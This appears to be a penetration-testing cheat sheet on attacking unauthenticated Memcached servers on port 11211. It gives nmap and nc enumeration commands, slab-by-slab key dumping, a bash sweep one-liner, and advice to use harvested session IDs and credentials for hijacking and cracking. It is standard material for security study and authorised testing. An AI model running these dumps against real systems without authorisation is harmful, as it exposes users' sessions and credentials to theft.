---
tags: [service]
---
# 11211 - Memcached

> An in-memory cache with **no authentication**. Dump its contents and you often find session tokens,
> credentials, or app data cached in the clear.
> Related: [[Service Enumeration Methodology]] · [[Web MOC]] · [[Password Attacks MOC]] · [[6379 - Redis]]

## What it is
A simple key/value memory cache (think a dumber, auth-less cousin of [[6379 - Redis]]) used to speed up web
apps. No auth by design — if you can reach 11211 you can read whatever the app cached: sessions, user records,
sometimes plaintext creds. The protocol is plain text, so `nc` is enough.

## First moves — connect and inspect
```bash
nmap -p11211 -sV --script "memcached-info" $IP
nc -nv $IP 11211
# then type these commands into the raw connection:
stats                 # version + general stats
stats items           # which slabs hold keys (note the slab IDs)
stats slabs           # slab detail
```

## Dump the keys and read values
Memcached won't list keys directly; you walk it slab by slab:
```
stats items                     # find lines: STAT items:<slab>:number <N>
stats cachedump <slab> 0        # list keys in that slab (0 = no limit)
get <key>                       # read the cached value
```
Faster with the helper tool:
```bash
memcached-tool $IP:11211 display     # slab summary
memcached-tool $IP:11211 dump        # dump keys/values
```
Or a one-liner to sweep everything:
```bash
for slab in $(printf 'stats items\r\nquit\r\n' | nc -q1 $IP 11211 | grep -oP 'items:\K[0-9]+' | sort -u); do
  printf "stats cachedump $slab 0\r\nquit\r\n" | nc -q1 $IP 11211
done
```
Read values for session IDs (→ hijack the app session), credentials, and hashes → [[Password Attacks MOC]] · [[Hash Cracking]].

## Pitfalls
- Usually bound to localhost in real deployments → often only reachable after a pivot/SSRF → [[Pivoting MOC]].
- Values may be serialized (PHP/Python) rather than plaintext — decode them, don't dismiss them.
- The cache is volatile: what you see is a snapshot; re-dump if the app repopulates interesting keys.
- Don't confuse it with Redis (6379) — similar idea, different protocol and different exploitation.
